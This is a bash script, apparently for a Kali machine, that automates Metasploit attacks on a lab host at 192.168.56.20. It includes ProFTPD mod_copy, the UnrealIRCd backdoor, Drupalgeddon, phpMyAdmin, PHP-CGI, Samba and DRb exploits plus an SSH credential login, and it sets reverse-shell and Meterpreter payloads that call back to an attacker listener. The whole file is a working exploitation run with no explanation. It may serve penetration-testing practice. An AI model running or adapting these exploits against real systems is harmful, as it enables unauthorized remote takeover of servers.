#!/bin/bash
# Kali: the Part 2 exploit set, one Metasploit console per module so that a hang in one cannot take the rest.
set -u
T=192.168.56.20
L=192.168.56.10
D=/tmp/p2
mkdir -p $D; rm -f $D/*.log $D/*.rc
mkrc(){ cat > "$D/$1.rc"; }

mkrc proftpd <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4444
use exploit/unix/ftp/proftpd_modcopy_exec
set RPORT 21
set SITEPATH /var/www/html
set TARGETURI /
set PAYLOAD cmd/unix/reverse_perl
run
sleep 25
sessions -l
exit -y
RC

mkrc unreal <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4445
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RPORT 6697
set PAYLOAD cmd/unix/reverse_bash
run
sleep 45
sessions -l
set PAYLOAD cmd/unix/reverse_perl
set LPORT 4455
run
sleep 45
sessions -l
set RPORT 6667
set LPORT 4465
run
sleep 45
sessions -l
exit -y
RC

mkrc continuum <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4446
use exploit/linux/http/apache_continuum_cmd_exec
set RPORT 8080
set PAYLOAD linux/x86/meterpreter/reverse_tcp
run
sleep 30
sessions -l
exit -y
RC

mkrc drupal <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4447
use exploit/unix/webapp/drupal_drupalgeddon2
set RPORT 80
set TARGETURI /drupal/
set PAYLOAD php/reverse_php
run
sleep 30
sessions -l
exit -y
RC

mkrc ssh_login <<'RC'
setg RHOSTS 192.168.56.20
use auxiliary/scanner/ssh/ssh_login
set RPORT 22
set USERNAME vagrant
set PASSWORD vagrant
set STOP_ON_SUCCESS true
set CreateSession true
run
sleep 10
sessions -l
exit -y
RC

mkrc phpmyadmin <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4448
use exploit/multi/http/phpmyadmin_preg_replace
set RPORT 80
set TARGETURI /phpmyadmin/
set USERNAME root
set PASSWORD "root"
set PAYLOAD php/meterpreter/reverse_tcp
run
sleep 30
sessions -l
set PASSWORD ""
set LPORT 4458
run
sleep 30
sessions -l
exit -y
RC

mkrc drupageddon <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4449
use exploit/multi/http/drupal_drupageddon
set RPORT 80
set TARGETURI /drupal/
set PAYLOAD php/reverse_php
run
sleep 30
sessions -l
exit -y
RC

mkrc phpcgi <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4450
use exploit/multi/http/php_cgi_arg_injection
set RPORT 80
set TARGETURI /index.php
set PAYLOAD php/meterpreter/reverse_tcp
run
sleep 25
sessions -l
exit -y
RC

mkrc samba <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4451
use exploit/multi/samba/usermap_script
set RPORT 445
set PAYLOAD cmd/unix/reverse
run
sleep 25
sessions -l
exit -y
RC

mkrc drb <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4452
use exploit/linux/misc/drb_remote_codeexec
set URI druby://192.168.56.20:9000
set PAYLOAD cmd/unix/reverse
run
sleep 25
sessions -l
exit -y
RC


mkrc samba_pipename <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4453
use exploit/linux/samba/is_known_pipename
set RPORT 445
set SMB_SHARE_NAME public
set PAYLOAD cmd/unix/reverse_bash
run
sleep 30
sessions -l
exit -y
RC

for m in proftpd unreal ssh_login samba_pipename continuum drupal drupageddon phpmyadmin phpcgi drb; do
  echo "=== 2.$m start ==="
  timeout 330 msfconsole -q -n -r "$D/$m.rc" </dev/null > "$D/$m.log" 2>&1
  echo "msf_rc=$? ($m)"
  grep -E "session [0-9]+ opened|Exploit completed|Exploit failed|no session|Auxiliary module|Login Successful|Login Failed|Success: |\[-\]|\[\+\]" "$D/$m.log" | tail -8
  echo "--- $m full log tail"
  tail -18 "$D/$m.log"
  echo
done

echo "=== all sessions across the consoles ==="
grep -hE "session [0-9]+ opened" $D/*.log
echo "=== END PART 2 ==="
